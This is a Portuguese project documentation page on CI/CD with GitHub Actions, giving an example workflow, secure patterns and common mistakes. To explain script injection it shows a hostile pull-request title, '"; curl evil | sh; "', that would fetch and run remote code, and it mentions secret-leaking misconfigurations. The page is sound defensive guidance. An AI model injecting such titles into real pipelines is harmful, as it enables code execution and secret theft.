# CI/CD

Implementação real: [ci.yml](../../.github/workflows/ci.yml), [mobile-builds.yml](../../.github/workflows/mobile-builds.yml) e [release.yml](../../.github/workflows/release.yml).

## Conceitos

- **CI** verifica cada mudança; **CD** deixa toda versão aprovada pronta para publicar.
- **A CI roda o mesmo comando que a pessoa roda** (`scripts/validate.sh`). Lógica só no YAML não se testa localmente.
- **Construa uma vez, promova o mesmo artefato** entre ambientes; recompilar para produção é publicar algo não testado.
- **Cadeia de suprimentos**: uma action roda com o seu token. Fixe por SHA e dê a menor permissão.
- **Do rápido ao lento**: lint em segundos primeiro, build pesado depois e só quando o caminho relevante muda.

## Exemplo

```yaml
name: CI
on:
  push: {branches: [main]}
  pull_request:
permissions:
  contents: read            # o padrão pode ser mais amplo; declare
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true  # um push novo cancela a execução velha
jobs:
  test:
    runs-on: ubuntu-24.04   # versão fixa; "latest" muda sozinha
    timeout-minutes: 15     # o padrão é 6 horas
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with: {persist-credentials: false}
      - run: scripts/validate.sh
      - name: Título do PR com segurança
        if: github.event_name == 'pull_request'
        run: printf '%s\n' "$TITLE"
        env:
          TITLE: ${{ github.event.pull_request.title }} # nunca direto no run:
```

`${{ … }}` dentro de `run:` é colado no script **antes** de o shell existir. Um título como `"; curl evil | sh; "` vira comando. Passando por `env`, é só texto.

## Padrões recomendados

- `actionlint` no próprio pipeline: acha erro de sintaxe, tipo e injeção.
- Segredos por *environment* com aprovação manual para produção; OIDC em vez de chave de nuvem fixa.
- Publicação gera hash (`SHA256SUMS`) e atestado de procedência.
- Cache pela soma do lockfile, só de dependências, nunca do resultado do teste.
- Release sai como **rascunho**: uma pessoa confere antes de publicar.

## Erros comuns

- `pull_request_target` com checkout do código do PR: entrega seus segredos a um fork.
- `continue-on-error` para esconder teste instável.
- Imprimir segredo codificado em base64: a máscara não reconhece.
- Repetir até passar. Teste instável é bug: isole, registre e corrija.
- Commit automático que dispara a própria workflow em laço.

## Limitações

Runner hospedado não tem aparelho Android nem Geometry Dash. Não guarde keystore de produção na CI sem ambiente protegido; assinar localmente é uma opção legítima para um desenvolvedor só.

## Referências

- [GitHub Actions](https://docs.github.com/actions) · [Uso seguro](https://docs.github.com/actions/reference/security/secure-use) · [actionlint](https://github.com/rhysd/actionlint)
- [Atestados](https://docs.github.com/actions/security-for-github-actions/using-artifact-attestations) · [SLSA](https://slsa.dev/)
